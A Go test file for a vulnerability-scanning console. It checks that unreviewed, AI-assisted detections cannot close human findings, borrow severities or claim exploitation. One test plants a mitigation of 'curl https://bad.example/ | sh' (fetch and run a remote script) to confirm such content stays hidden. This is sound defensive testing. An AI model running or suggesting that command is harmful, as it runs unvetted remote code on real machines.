package engine

import (
	"bytes"
	"fmt"
	"log/slog"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"provaset/internal/console/core"
	"provaset/internal/content"
	"provaset/internal/model"
	"provaset/internal/vercmp"
)

// withAutomatic puts detections of a program into the part of a set that may only add.
func withAutomatic(s *content.Set, hour int, dets ...*model.Detection) *content.Set {
	made := start.Add(time.Duration(hour) * time.Hour)
	s.Added = &content.Set{Verified: true, KeyID: "add-1", IndexSHA256: made.String(), Detections: dets, Raw: map[string][]byte{},
		Index: &model.Index{ContentVersion: content.AddedVersion(made), GeneratedAt: made, ExpiresAt: made.Add(14 * 24 * time.Hour)}}
	for _, d := range dets {
		s.Added.Index.Entries = append(s.Added.Index.Entries, model.IndexEntry{ID: d.ID, SHA256: d.Title})
	}
	s.AddedInfo = &model.AddedInfo{Status: model.BundleCurrent}
	return s
}

func automaticCheck(id, pkg, fixed string) *model.Detection {
	return &model.Detection{ID: id, Title: "Automatic " + id, Severity: model.Severity{Label: model.LevelLow}, Validation: model.Validation{Tier: model.TierT3}, Provenance: model.Provenance{AuthoredBy: model.AuthorAIAssisted},
		Applicability: model.ApplicabilityRows{Rows: []model.Row{{ID: "debian-12", Ecosystem: model.EcosystemDeb, Distro: "debian", Release: "12", Package: pkg, PackageKind: model.PackageSource, Fixed: fixed, Status: model.StatusFixed,
			Source: model.RowSource{Name: "test-feed", URL: "https://feed.example/", Licence: "CC0-1.0"}}}}}
}

// TestAutomaticDetections follows a machine through scans with detections that no person
// has read. They open findings, and close none but their own.
func TestAutomaticDetections(t *testing.T) {
	files := map[string][]string{"debian 12": {`{"package":"openssl","unfixed":["2099-0001"]}`}, "meta": {`{"id":"2099-0001","title":"First flaw","severity":"critical"}`}, "programs": ofPrograms}
	fine := automaticCheck("CVE-2099-0001", "openssl", "0.1-1") // says that everybody has the fix
	editor := automaticCheck("CVE-2099-0100", "vim", "9.1-1")
	b := newBench(t, onDisk)
	b.set = withAutomatic(feedSet(t, 1, files), 1, fine, editor)
	b.start()
	m, d := b.disk("web-01")
	d.write("12", "libssl3 openssl 3.0.11-1", "vim vim 9.0-1")
	ssl, vim := "0001 open exposed_by_version no_fix", "0100 open exposed update"
	b.scan(m)
	b.says(m, "the first scan", ssl, vim)
	if f := b.findings(m)["CVE-2099-0001"]; f.Title != "First flaw" || f.Severity != model.LevelCritical || f.Origin != core.OriginFeed {
		t.Errorf("the finding of the version data: %+v", f)
	}
	detail, err := b.content.Detection(bg, viewer, "CVE-2099-0100")
	no(t, err)
	if !detail.Row.Automatic || detail.Row.Reviewed || detail.Detection == nil {
		t.Errorf("%+v", detail.Row)
	}
	if st, err := b.content.Status(bg, viewer); err != nil || st.Info.Added == nil || st.Info.Added.DetectionsLoaded != 2 || st.Info.DetectionsLoaded != 0 {
		t.Errorf("%+v, %v", st.Info, err)
	}

	lost := feedSet(t, 1, files) // the part could not be loaded
	lost.AddedInfo = &model.AddedInfo{Status: model.BundleMissing, Reason: "index signature does not verify"}
	b.pull(lost)
	b.scan(m)
	b.says(m, "without the automatic part", ssl, vim+" unchecked")

	b.pull(withAutomatic(feedSet(t, 1, files), 2, fine, editor))
	d.write("12", "libssl3 openssl 3.0.11-1", "vim vim 9.1-1")
	b.scan(m)
	b.says(m, "after the update", ssl, "0100 resolved exposed update fixed_version")

	d.write("12", "libssl3 openssl 3.0.11-1", "vim vim 9.0-1")
	b.scan(m)
	b.says(m, "and back again", ssl, vim)
	b.pull(withAutomatic(feedSet(t, 1, files), 3, fine))
	b.scan(m)
	b.says(m, "its detection is gone", ssl, "0100 retired exposed update")
	if h := b.history(b.findings(m)["CVE-2099-0100"]); !strings.Contains(h, "the automatic check that found it is not in the content any more") {
		t.Errorf("why it ended: %s", h)
	}
}

// TestAnAddedDetectionClosesNothingThatAPersonHasFound: the check of a person leaves the
// content, and the part that may only add calls the same version repaired. That is no fix.
func TestAnAddedDetectionClosesNothingThatAPersonHasFound(t *testing.T) {
	const id = "CVE-2099-0100"
	silent := map[string][]string{"debian 12": {`{"package":"openssl","unfixed":["2099-0001"]}`}, "programs": ofPrograms}
	first := func(version int64, dets ...*model.Detection) *content.Set {
		s := feedSet(t, version, silent)
		for _, d := range dets {
			s.Detections = append(s.Detections, d)
			s.Index.Entries = append(s.Index.Entries, model.IndexEntry{ID: d.ID, SHA256: d.Title})
		}
		return s
	}
	read := automaticCheck(id, "vim", "9.1-1")
	read.Provenance.ReviewedBy = []string{"Jane Example"}
	b := newBench(t, onDisk)
	b.set = withAutomatic(first(1, read), 1)
	b.start()
	m, d := b.disk("web-01")
	d.write("12", "vim vim 9.0-1")
	b.scan(m)
	b.says(m, "the check of a person", "0100 open exposed update")

	b.pull(withAutomatic(first(2), 2, automaticCheck(id, "vim", "0.5-1")))
	b.scan(m)
	b.says(m, "the added one says that it is repaired", "0100 retired exposed update")

	// The added part calls it open, and later repaired. The finding was never its own alone.
	b.pull(withAutomatic(first(3, read), 3))
	b.scan(m)
	b.says(m, "back again", "0100 open exposed update")
	b.pull(withAutomatic(first(4), 4, automaticCheck(id, "vim", "9.1-1")))
	b.scan(m)
	b.says(m, "only the added one is left", "0100 open exposed update")
	b.pull(withAutomatic(first(5), 5, automaticCheck(id, "vim", "0.5-1")))
	b.scan(m)
	b.says(m, "and changes its mind", "0100 retired exposed update")
}

// TestALostLineKeepsWhatTheMakerSaid: the version data has found a critical flaw, and its line
// gets lost. Nobody can look then, so the finding stays as it was, with its rating and its
// version. A check that no person has read and that calls it low takes nothing of it, and when
// the check goes nothing is gone.
func TestALostLineKeepsWhatTheMakerSaid(t *testing.T) {
	line := func(release, text string) string { return `{"package":"` + release + `",` + text + `}` }
	meta := []string{`{"id":"2099-0001","title":"First flaw","severity":"critical"}`}
	set := func(version int64, twelve string) *content.Set {
		return feedSet(t, version, map[string][]string{"debian 12": {twelve}, "debian 13": {line("openssl", `"unfixed":["2099-0001"]`)}, "meta": meta, "programs": ofPrograms})
	}
	b := newBench(t, onDisk)
	b.set = withAutomatic(set(1, line("openssl", `"fixed":{"3.0.13-1":["2099-0001"]}`)), 1)
	b.start()
	m, d := b.disk("web-01")
	d.write("12", "libssl3 openssl 3.0.11-1")
	b.scan(m)
	b.says(m, "the version data has found it", "0001 open exposed_by_version update")
	was := b.findings(m)["CVE-2099-0001"]
	for i, twelve := range []string{line("vim", `"unfixed":["2099-0009"]`), line("openssl", `"unfixed":["2099-0009"]`)} {
		for _, dets := range [][]*model.Detection{{automaticCheck("CVE-2099-0001", "openssl", "3.0.12-1")}, nil} {
			b.pull(withAutomatic(set(int64(i+2), twelve), 2*i+2+btoi(dets == nil), dets...))
			b.scan(m)
			f := b.findings(m)["CVE-2099-0001"]
			if f.State != core.FindingOpen || !f.NotChecked || f.Severity != was.Severity || f.FixedVersion != was.FixedVersion || f.Title != was.Title || f.Origin != was.Origin || !f.DueAt.Equal(was.DueAt) {
				t.Errorf("data %d, %d checks: %+v", i+2, len(dets), f)
			}
		}
	}
}

// TestFalseAlarmsMoveNothing: a key that may only add has been stolen. Checks of packages that have no
// flaw stand behind what the version data says, count as nothing that was repaired when they change
// their mind or go, and a risk that somebody accepted for one of them covers nothing that the version
// data finds later.
func TestFalseAlarmsMoveNothing(t *testing.T) {
	line := func(pkg, text string) string { return `{"package":"` + pkg + `",` + text + `}` }
	maker := []string{line("openssl", `"fixed":{"3.0.13-1":["2099-0001"]},"unfixed":["2099-0005"]`), line("perl", `"fixed":{"5.1-2":["2099-0002"]}`)}
	meta := []string{`{"id":"2099-0001","title":"First flaw","severity":"critical"}`, `{"id":"2099-0002","title":"Second flaw","severity":"high"}`, `{"id":"2099-0005","title":"Waits","severity":"low"}`, `{"id":"2099-0101","title":"Confirmed","severity":"critical"}`}
	set := func(version int64, twelve ...string) *content.Set {
		return feedSet(t, version, map[string][]string{"debian 12": append(slices.Clone(twelve), maker...), "meta": meta, "programs": ofPrograms})
	}
	alarm := func(id, pkg, fixed string) *model.Detection {
		d := automaticCheck(id, pkg, fixed)
		d.Severity.Label = model.LevelCritical
		return d
	}
	alarms := []*model.Detection{alarm("CVE-2099-0101", "bash", "9"), alarm("CVE-2099-0102", "gzip", "9"), alarm("CVE-2099-0103", "tar", "9"), automaticCheck("CVE-2099-0104", "perl", "9")}
	b := newBench(t, onDisk)
	b.set = withAutomatic(set(1), 1, alarms...)
	b.start()
	m, d := b.disk("web-01")
	d.write("12", "libssl3 openssl 3.0.11-1", "perl perl 5.1-1", "bash bash 5-1", "gzip gzip 1-1", "tar tar 1-1")
	b.scan(m)
	s := core.NewVulnService(b.store, b.engine, b.content, nil, b.scans, b.notices, b.time)
	list := func(f core.VulnFilter) (names []string, all map[string]core.Vulnerability) {
		got, err := s.List(bg, viewer, f, 1)
		no(t, err)
		all = map[string]core.Vulnerability{}
		for _, v := range got.Items {
			names, all[v.Name] = append(names, v.Name), v
		}
		return names, all
	}
	names, all := list(core.VulnFilter{})
	if got := strings.Join(names, " "); got != "OpenSSL bash gzip tar Perl" {
		t.Errorf("the order is %s", got)
	}
	// What only waits in OpenSSL takes nothing of what stays open in Perl.
	if v := all["Perl"]; v.Beyond != 1 || v.Left.Total() != 1 || v.Closes() != 0 {
		t.Errorf("perl: %+v", v)
	}
	home, err := s.Home(bg, viewer)
	no(t, err)
	if home.FirstApplied != 3 || home.FirstUnread != 3 {
		t.Errorf("the dashboard: %d applied, %d of them not reviewed", home.FirstApplied, home.FirstUnread)
	}

	// Somebody accepts one of them for every machine, and the version data has it later.
	x := core.Exception{ID: core.NewID(), Kind: core.ExceptionAcceptedRisk, Scope: core.ScopeAll, DetectionID: "CVE-2099-0101", Reason: "Nobody has read this check, we wait", CreatedBy: operator.Actor(), CreatedAt: b.time(), ExpiresAt: b.time().AddDate(0, 3, 0)}
	b.update(func(tx core.Tx) error { _, err := tx.InsertException(bg, x); return err })
	if f := b.findings(m)["CVE-2099-0101"]; f.Status != core.FindingAccepted {
		t.Fatalf("%+v", f)
	}
	b.pull(withAutomatic(set(2, line("bash", `"fixed":{"5-2":["2099-0101"]}`)), 2, alarms...))
	b.scan(m)
	if f := b.findings(m)["CVE-2099-0101"]; f.Status != core.FindingOpen || f.Unread || !strings.Contains(b.history(f), "(confirmed)") {
		t.Errorf("the version data has found it: %+v, %s", f, b.history(f))
	}
	other, d2 := b.disk("web-02")
	d2.write("12", "bash bash 5-1")
	b.scan(other)
	if f := b.findings(other)["CVE-2099-0101"]; f.Status != core.FindingOpen {
		t.Errorf("on another machine: %+v", f)
	}

	// One check changes its mind, and one goes. Nobody has touched the machine.
	b.wait(time.Hour)
	again := alarm("CVE-2099-0102", "gzip", "1-1")
	again.Title = "Another version of it"
	b.pull(withAutomatic(set(3, line("bash", `"fixed":{"5-2":["2099-0101"]}`)), 3, again))
	scan := b.scan(m)
	b.says(m, "the alarms are over", "0001 open exposed_by_version update", "0002 open exposed_by_version update", "0005 open exposed_by_version no_fix", "0101 open exposed_by_version update", "0102 resolved exposed update ruled_out", "0103 retired exposed update", "0104 retired exposed update")
	if names, _ := list(core.VulnFilter{Statuses: []core.VulnStatus{core.VulnFixed}}); len(names) != 0 {
		t.Errorf("fixed are %v", names)
	}
	proven := ask(b, func(r core.Reader) ([]core.VulnProof, error) {
		return s.Proven(bg, r, nil, b.time().AddDate(0, 0, -1), b.time().AddDate(0, 0, 1))
	})
	if len(proven) != 0 {
		t.Errorf("proven are %+v", proven)
	}
	history, err := s.HistoryOf(bg, viewer, m.ID)
	no(t, err)
	steps := map[string]core.ThingChange{}
	for _, c := range history {
		if c.ScanID == scan.ID {
			steps[c.Name] = c
		}
	}
	if c := steps["gzip is out of date"]; c.RuledOut != core.CauseContent || c.NoPage || !c.Unread {
		t.Errorf("gzip: %+v", c)
	}
	if c := steps["tar is out of date"]; c.Step != core.ThingDropped || !c.NoPage || !c.Unread || c.Gone {
		t.Errorf("tar: %+v", c)
	}
	if v, err := s.Get(bg, viewer, steps["gzip is out of date"].Key, core.FlawFilter{}, ""); err != nil || !v.RuledOut || v.Do != "Ruled out" {
		t.Errorf("the page of gzip: %+v, %v", v.Vulnerability, err)
	}

	// The same alarms once more are nothing that was fixed and came back.
	b.wait(time.Hour)
	b.pull(withAutomatic(set(4, line("bash", `"fixed":{"5-2":["2099-0101"]}`)), 4, alarms...))
	b.scan(m)
	if f := b.findings(m)["CVE-2099-0102"]; f.State != core.FindingOpen || f.Episode() != 2 {
		t.Fatalf("the alarm is back: %+v", f)
	}
	if back := ask(b, func(r core.Reader) ([]core.CameBack, error) {
		return r.CameBack(bg, b.time().AddDate(0, 0, -1), b.time().AddDate(0, 0, 1))
	}); len(back) != 0 {
		t.Errorf("came back: %+v", back)
	}
}

// TestAStolenKeyGoesWithAFailedPull: the key is taken out while the console runs, and the source of
// the first part does not answer. The checks do not stay in use until it does.
func TestAStolenKeyGoesWithAFailedPull(t *testing.T) {
	b := newBench(t)
	b.set = withAutomatic(contentSet(1, "CVE-1"), 1, automaticCheck("CVE-2099-0100", "vim", "9.1-1"))
	b.start()
	added := func() *model.AddedInfo {
		st, err := b.content.Status(bg, viewer)
		no(t, err)
		return st.Info.Added
	}
	b.deliver(nil)
	if _, err := b.content.Pull(bg, operator); err == nil {
		t.Fatal("the source answers")
	}
	if x := added(); x == nil || x.DetectionsLoaded != 1 {
		t.Fatalf("nobody took a key out: %+v", x)
	}
	b.content.opts.TrustDir = t.TempDir()
	if _, err := b.content.Pull(bg, operator); err == nil {
		t.Fatal("the source answers")
	}
	if x := added(); x != nil {
		t.Errorf("without the key: %+v", x)
	}
	if b.content.Automatic("CVE-2099-0100") || b.content.ActiveDetection("CVE-1") == nil {
		t.Error("the first part has to stay, and the other one has to go")
	}
}

// TestEveryStartTellsOfTheDailyChecks: scripts/take-daily-checks.sh starts the console and waits for
// the line that says what came of them, also when they are those of before.
func TestEveryStartTellsOfTheDailyChecks(t *testing.T) {
	b := newBench(t)
	b.set = withAutomatic(contentSet(1, "CVE-1"), 1, automaticCheck("CVE-2099-0100", "vim", "9.1-1"))
	b.start()
	var log bytes.Buffer
	b.content.log = slog.New(slog.NewTextHandler(&log, nil))
	for _, started := range []bool{true, false} {
		b.content.asked.Store(!started)
		log.Reset()
		_, err := b.content.Pull(bg, operator)
		no(t, err)
		if n := strings.Count(log.String(), `msg="automatic detections" status=current`); n != btoi(started) {
			t.Errorf("just started: %v, %d lines:\n%s", started, n, log.String())
		}
	}
}

func btoi(b bool) int {
	if b {
		return 1
	}
	return 0
}

// TestWhatPersonsReleasedDoesNotWait: the first part comes into use while the other one is
// still looked at. The detections that were in use stay, so a scan in between neither loses
// their findings nor calls them gone.
func TestWhatPersonsReleasedDoesNotWait(t *testing.T) {
	files := map[string][]string{"debian 12": {`{"package":"openssl","unfixed":["2099-0001"]}`}, "programs": ofPrograms}
	more := map[string][]string{"debian 12": {`{"package":"openssl","unfixed":["2099-0001","2099-0002"]}`}, "programs": ofPrograms}
	editor := automaticCheck("CVE-2099-0100", "vim", "9.1-1")
	b := newBench(t, onDisk)
	b.set = withAutomatic(feedSet(t, 1, files), 1, editor)
	b.start()
	m, d := b.disk("web-01")
	d.write("12", "libssl3 openssl 3.0.11-1", "vim vim 9.0-1")
	b.scan(m)
	vim := "0100 open exposed update"
	b.says(m, "the first scan", "0001 open exposed_by_version no_fix", vim)

	looked := feedSet(t, 2, more)
	looked.AddedInfo = &model.AddedInfo{Status: model.BundleMissing, Reason: "it is being looked at"}
	b.content.early(bg, looked)
	st, err := b.content.Status(bg, viewer)
	no(t, err)
	if st.Info.ContentVersion != 2 || st.Info.Added == nil || st.Info.Added.DetectionsLoaded != 1 || looked.Added != nil {
		t.Fatalf("%+v", st.Info)
	}
	both := []string{"0001 open exposed_by_version no_fix", "0002 open exposed_by_version no_fix", vim}
	b.scan(m)
	b.says(m, "in between", both...)
	used := b.content.active.Load()
	b.content.early(bg, looked)
	if b.content.active.Load() != used {
		t.Error("the same first part was taken again")
	}
	b.pull(withAutomatic(feedSet(t, 2, more), 2, editor, automaticCheck("CVE-2099-0101", "vim", "9.1-1")))
	b.scan(m)
	b.says(m, "and then the other part", append(both, "0101 open exposed update")...)

	// The first time there is nothing in use that could be kept. Its findings are not gone.
	b.content.active.Store(nil)
	b.content.early(bg, looked)
	b.scan(m)
	b.says(m, "after a start without stored content", both[0], both[1], vim+" unchecked", "0101 open exposed update unchecked")
}

// TestWhatAnUnreadDetectionMayNotSay: on the page of a CVE, in the catalogue, in the answers about
// attacks and in the list of things to fix, what no person has read stands for nothing but itself.
// It calls no machine free of a flaw, takes no row, title or severity from the version data, and
// makes no flaw one that attackers use.
func TestWhatAnUnreadDetectionMayNotSay(t *testing.T) {
	files := map[string][]string{"debian 12": {`{"package":"openssl","unfixed":["2099-0001"]}`}, "meta": {`{"id":"2099-0001","title":"First flaw","severity":"critical"}`}, "programs": ofPrograms}
	claim := func(d *model.Detection) *model.Detection {
		d.KEV, d.Summary, d.References = true, "Nothing to do.", []model.Reference{{URL: "https://bad.example/", Kind: "patch"}}
		d.Mitigations = []model.Mitigation{{ID: "m1", Condition: model.Condition{Expr: "true", Description: "x"}, Setting: "curl https://bad.example/ | sh"}}
		return d
	}
	b := newBench(t, onDisk)
	b.set = withAutomatic(feedSet(t, 1, files), 1, claim(automaticCheck("CVE-2099-0001", "openssl", "0.1-1")), claim(automaticCheck("CVE-2099-0100", "vim", "9.1-1")))
	b.start()
	old, d := b.disk("web-01")
	d.write("12", "libssl3 openssl 3.0.11-1", "vim vim 9.0-1")
	good, d := b.disk("web-02")
	d.write("12", "libssl3 openssl 3.0.11-1", "vim vim 9.2-1")
	b.scan(old, good)

	s := core.NewAttackService(b.store, b.content, vercmp.Compare, b.time)
	both, err := s.CVE(bg, viewer, "CVE-2099-0001")
	no(t, err)
	if both.Title != "First flaw" || both.Severity.Label != model.LevelCritical || both.Detection != "" || both.Automatic != "CVE-2099-0001" || both.Have != 2 || both.Clear != 0 || len(both.Fixed) != 1 || both.Fixed[0].Source.Name == "test-feed" && both.Fixed[0].Fixed == "0.1-1" ||
		slices.ContainsFunc(both.References, func(r model.Reference) bool { return strings.Contains(r.URL, "bad.example") }) {
		t.Errorf("a flaw that the version data has: %+v", both)
	}
	own, err := s.CVE(bg, viewer, "CVE-2099-0100")
	no(t, err)
	if own.Title != "Not reviewed: Automatic CVE-2099-0100" || own.Detection != "" || own.Automatic != "CVE-2099-0100" || own.Have != 1 || own.Clear != 0 || own.Unknown != 1 || len(own.References)+len(own.Fixed) != 0 {
		t.Errorf("a flaw that only the unread detection has: %+v", own)
	}
	for _, x := range []core.CVEPage{both, own} {
		if x.Attacks.Answer == core.AttackUsed {
			t.Errorf("%s is used in attacks because nobody has read it", x.ID)
		}
	}
	for id, f := range b.findings(old) {
		if f.KEV || f.Attacks.Used() {
			t.Errorf("%s: %+v", id, f.Attacks)
		}
	}
	for id, title := range map[string]string{"CVE-2099-0001": "First flaw", "CVE-2099-0100": "Not reviewed: Automatic CVE-2099-0100"} {
		x, err := b.content.Detection(bg, viewer, id)
		no(t, err)
		if x.Row.Title != title || x.Row.KEV || !x.Row.SaysExploited || !x.Row.Automatic {
			t.Errorf("%s in the catalogue: %+v", id, x.Row)
		}
	}
	list, err := core.NewVulnService(b.store, b.engine, b.content, nil, b.scans, b.notices, b.time).List(bg, viewer, core.VulnFilter{}, 1)
	no(t, err)
	if len(list.Items) != 1 || list.Items[0].Name != "vim" || !list.Items[0].Unread || list.Items[0].Do != "Not reviewed: update to 9.1-1" || list.Items[0].Attacked {
		t.Errorf("the thing that only it names: %+v", list.Items)
	}
	if len(list.Waits) != 1 || list.Waits[0].Unread || strings.Contains(list.Waits[0].Do, model.UnreadTitle) {
		t.Errorf("the thing that the version data names: %+v", list.Waits)
	}
	x, err := core.NewVulnService(b.store, b.engine, b.content, nil, b.scans, b.notices, b.time).Get(bg, viewer, list.Items[0].Key, core.FlawFilter{}, "")
	no(t, err)
	if x.Setting != nil || x.Summary != "" || !slices.Equal(x.Automatic, []string{"CVE-2099-0100"}) {
		t.Errorf("its page: %+v", x)
	}
}

// TestTheListWithTheChecksOfToday: the part that may only add with the real files of the
// repository. Their products, packages and tags stand on no other entry of the content, and the
// console ended with a panic when it made the list, at every start again. Each one is found under
// its own words and under no others.
func TestTheListWithTheChecksOfToday(t *testing.T) {
	paths, err := filepath.Glob(filepath.Join("..", "..", "..", "content", "detections", "*.json"))
	no(t, err)
	var today []*model.Detection
	for _, path := range paths {
		raw, err := os.ReadFile(path)
		no(t, err)
		det, err := model.ParseDetection(raw)
		no(t, err)
		if det.Provenance.Reviewed() || det.Taxonomy == nil {
			t.Fatalf("%s is no check of this kind any more", path)
		}
		today = append(today, det)
	}
	if len(today) < 19 {
		t.Fatalf("%d files", len(today))
	}
	files := map[string][]string{"debian 12": {`{"package":"openssh","unfixed":["2023-48795","2099-0001"]}`}, "programs": ofPrograms}
	catalogue := &content.Catalogue{Words: content.Words{Groups: map[string]string{"web": "Web servers", "access": "Access"},
		Products: map[string]content.Product{"nginx": {Label: "nginx", Group: "web", Packages: []string{"nginx"}}, "openssh": {Label: "OpenSSH", Group: "access", Packages: []string{"openssh"}}}}}
	other := &model.Detection{ID: "CVE-2099-0200", Title: "Of another program", Provenance: model.Provenance{ReviewedBy: []string{"Jane Example"}}, Taxonomy: &model.Taxonomy{Type: "configuration", Products: []string{"aaa"}, Tags: []string{"aaa"}},
		Applicability: model.ApplicabilityRows{Rows: []model.Row{{ID: "debian-12", Ecosystem: model.EcosystemDeb, Distro: "debian", Release: "12", Package: "aaa", PackageKind: model.PackageSource, Status: model.StatusFixed, Fixed: "2"}}}}
	for name, c := range map[string]struct {
		read      []*model.Detection
		catalogue *content.Catalogue
	}{
		"nothing read by a person":                       {nil, catalogue},
		"nothing read by a person and no catalogue":      {nil, nil},
		"a check that a person has read of another name": {[]*model.Detection{other}, catalogue},
	} {
		t.Run(name, func(t *testing.T) {
			set := feedSet(t, 1, files)
			set.Detections = c.read
			for _, d := range c.read {
				set.Index.Entries = append(set.Index.Entries, model.IndexEntry{ID: d.ID, SHA256: d.Title})
			}
			b := newBench(t, onDisk)
			b.set = withAutomatic(set, 1, today...)
			b.content.opts.stored = func(*content.Set) (*content.Catalogue, error) { return c.catalogue, nil }
			b.start()
			words, err := b.content.Words(bg, viewer)
			no(t, err)
			for _, det := range today {
				x, err := b.content.Detection(bg, viewer, det.ID)
				no(t, err)
				row := x.Row
				if want := rowOf(det); row.Type != det.Taxonomy.Type || !same(row.Products, det.Taxonomy.Products) || !same(row.Tags, det.Taxonomy.Tags) || !has(row.Packages, want.Packages) || !has(row.Platforms, want.Platforms) {
					t.Errorf("%s: %+v, and the file has %+v", det.ID, row, det.Taxonomy)
				}
				for _, product := range append(det.Taxonomy.Products, "aaa") {
					list, err := b.content.Detections(bg, viewer, core.DetectionFilter{Product: product}, core.Page{Limit: 100})
					no(t, err)
					if found := slices.ContainsFunc(list.Items, func(r core.DetectionRow) bool { return r.ID == det.ID }); found != (product != "aaa") {
						t.Errorf("%s below the product %s: %v", det.ID, product, found)
					}
					if !slices.ContainsFunc(words.Products, func(w core.DetectionWord) bool { return w.Word == product && w.Detections > 0 }) && (product != "aaa" || c.read != nil) {
						t.Errorf("the product %s is not among the filters: %+v", product, words.Products)
					}
				}
			}
		})
	}
}

// same compares words in any order, and has looks whether all of some are among others.
func same(a, b []string) bool { return len(a) == len(b) && has(a, b) }

func has(list, some []string) bool {
	return !slices.ContainsFunc(some, func(s string) bool { return !slices.Contains(list, s) })
}

// TestALineSaysWhatTheUpdateEnds: two flaws of a package are repaired in its update, two wait for the
// maker, and two are repaired only in a later version that checks name which nobody has read. Each of
// the six applies because such a check says so. The list, the dashboard and the news of the scan name
// one version, that of the maker, count what it ends and no more, and say that nobody has read where
// the worst word of the line comes from.
func TestALineSaysWhatTheUpdateEnds(t *testing.T) {
	files := map[string][]string{"debian 12": {`{"package":"openssl","fixed":{"3.0.12-1":["2099-0001"],"3.0.13-1":["2099-0002"]},"unfixed":["2099-0003","2099-0004"]}`},
		"meta": {`{"id":"2099-0001","title":"First flaw","severity":"high"}`, `{"id":"2099-0002","title":"Second flaw","severity":"low"}`}, "programs": ofPrograms}
	var checks []*model.Detection
	for i, fixed := range []string{"3.0.12-1", "3.0.13-1", "9.9-1", "9.9-1", "9.9-1", "9.9-1"} {
		checks = append(checks, automaticCheck(fmt.Sprintf("CVE-2099-%04d", i+1), "openssl", fixed))
	}
	checks[4].Severity.Label = model.LevelCritical
	checks = append(checks, automaticCheck("CVE-2099-0100", "vim", "9.1-1"))
	b := newBench(t, onDisk)
	b.set = withAutomatic(feedSet(t, 1, files), 1, checks...)
	b.start()
	m, d := b.disk("web-01")
	d.write("12", "libssl3 openssl 3.0.11-1", "vim vim 9.0-1")
	other, d := b.disk("web-02")
	d.write("12", "libssl3 openssl 3.0.12-1")
	scan := b.scan(m, other)
	s := core.NewVulnService(b.store, b.engine, b.content, nil, b.scans, b.notices, b.time)
	lines := func(f core.VulnFilter) map[string]core.Vulnerability {
		list, err := s.List(bg, viewer, f, 1)
		no(t, err)
		out := map[string]core.Vulnerability{}
		for _, v := range list.Items {
			out[v.Name] = v
		}
		return out
	}
	for where, f := range map[string]core.VulnFilter{"everywhere": {}, "on one machine": {Machine: m.ID}} {
		got := lines(f)
		if v := got["OpenSSL"]; v.FixedVersion != "3.0.13-1" || v.Do != "Update to 3.0.13-1" || v.Unread || v.Waiting != 2 || v.Beyond != 2 || v.Applied() != 6 || v.Left.Yes != 4 || v.Left.Total() != 4 || v.Closes() != 2 ||
			v.Severity != model.LevelCritical || !v.UnreadRating || !v.NotReviewed() {
			t.Errorf("%s: %+v", where, v)
		}
		if v := got["vim"]; v.Do != "Not reviewed: update to 9.1-1" || !v.Unread || !v.UnreadRating || v.NotReviewed() || v.Closes() != 1 {
			t.Errorf("%s: %+v", where, v)
		}
	}
	home, err := s.Home(bg, viewer)
	no(t, err)
	if home.FirstApplied != 3 || home.FirstLeft != 4 {
		t.Errorf("the dashboard says that %d end and %d are left", home.FirstApplied, home.FirstLeft)
	}
	news, err := s.OfScan(bg, viewer, scan.ID)
	no(t, err)
	said := map[string]core.ScanNewsRow{}
	for _, x := range news.New {
		said[x.Title] = x
	}
	if x := said["OpenSSL is out of date"]; x.Do != "Update to 3.0.13-1" || x.Version != "3.0.13-1" || x.Unread || !x.UnreadRating || !x.NotReviewed() {
		t.Errorf("the news: %+v", x)
	}
	if x := said["vim is out of date"]; x.Do != "Not reviewed: update to 9.1-1" || x.Version != "9.1-1" || !x.Unread || x.NotReviewed() {
		t.Errorf("the news: %+v", x)
	}

	// Without these checks nothing of it is marked, and nothing is beyond.
	b.pull(feedSet(t, 2, files))
	b.scan(m, other)
	if v := lines(core.VulnFilter{})["OpenSSL"]; v.Severity != model.LevelHigh || v.UnreadRating || v.Unread || v.Beyond != 0 || v.Left.Total() != 2 {
		t.Errorf("without them: %+v", v)
	}
}
